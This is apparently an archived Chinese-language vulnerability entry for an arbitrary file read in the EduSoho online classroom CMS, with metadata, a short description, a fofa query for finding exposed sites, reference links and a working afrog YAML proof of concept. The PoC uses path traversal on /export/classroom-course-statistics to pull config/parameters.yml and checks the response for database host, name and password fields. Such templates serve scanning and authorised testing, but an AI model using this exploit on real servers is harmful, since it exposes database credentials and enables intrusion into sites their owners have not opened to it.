---
title: 'edusohu-classroom-course-statistics-fileread: Edusoho网络课堂cms存在任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Edusoho网络课堂cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/edusohu-classroom-course-statistics-fileread.yaml
biupoc_url: https://poc.biu.life/ti/uhdeYZUC5E440AeJK4qxm8LorThKNhr0LzWhmv-oXLjpsnWsnb1uuw09KlUALPErnwm7BxOeQSpT-9subW-lNWGHWmorOE_SHhf-j0QxgaDq_IZeE_OPEm6QGPvDjiisIOd1VQdm7Bow8mt2Dnp2B9W-_4IP
references:
- https://github.com/adysec/POC/blob/main/wpoc/EduSoho/EduSoho%E6%95%99%E5%9F%B9%E7%B3%BB%E7%BB%9Fclassropm-course-statistics%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2451582.html
- https://cn-sec.com/archives/2523189.html
- https://www.vulncheck.com/advisories/edusoho-arbitrary-file-read-via-classroom-course-statistics
- https://github.com/advisories/GHSA-m2j3-f8mq-gqq6
- https://www.sentinelone.com/vulnerability-database/cve-2023-7335/
- https://cn-sec.com/archives/2526212.html
---

# edusohu-classroom-course-statistics-fileread: Edusoho网络课堂cms存在任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uhdeYZUC5E440AeJK4qxm8LorThKNhr0LzWhmv-oXLjpsnWsnb1uuw09KlUALPErnwm7BxOeQSpT-9subW-lNWGHWmorOE_SHhf-j0QxgaDq_IZeE_OPEm6QGPvDjiisIOd1VQdm7Bow8mt2Dnp2B9W-_4IP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Edusoho网络课堂cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Edusoho网络课堂是面向个人、学校、培训机构及企业用户的友好、开源、高性价比的在线教育建站系统。Edusoho网络课堂存在任意文件读取漏洞fofa: title="EduSoho"

## PoC

```yaml
id: edusohu-classroom-course-statistics-fileread

info:
  name: Edusoho网络课堂cms存在任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    Edusoho网络课堂是面向个人、学校、培训机构及企业用户的友好、开源、高性价比的在线教育建站系统。Edusoho网络课堂存在任意文件读取漏洞
    fofa: title="EduSoho"
  reference:
    - https://mp.weixin.qq.com/s/NPpLQI7eET1NR2FHIJfNww
  tags: edusoho,fileread
  created: 2024/02/28

rules:
  r0:
    request:
      method: GET
      path: /export/classroom-course-statistics?fileNames[]=../../../config/parameters.yml
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'parameters:') &&
      response.body.bcontains(b'database_driver:') &&
      response.body.bcontains(b'database_host:') &&
      response.body.bcontains(b'database_port:') &&
      response.body.bcontains(b'database_name:') &&
      response.body.bcontains(b'database_password:')
expression: r0()
```

独立文件：[`pocs/2025/2025_edusohu-classroom-course-statistics-fileread-edusoho网络课堂cms存在任意文件读取.yaml`](../../pocs/2025/2025_edusohu-classroom-course-statistics-fileread-edusoho网络课堂cms存在任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/edusohu-classroom-course-statistics-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/EduSoho/EduSoho%E6%95%99%E5%9F%B9%E7%B3%BB%E7%BB%9Fclassropm-course-statistics%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2451582.html
- https://cn-sec.com/archives/2523189.html
- https://www.vulncheck.com/advisories/edusoho-arbitrary-file-read-via-classroom-course-statistics
- https://github.com/advisories/GHSA-m2j3-f8mq-gqq6
- https://www.sentinelone.com/vulnerability-database/cve-2023-7335/
- https://cn-sec.com/archives/2526212.html
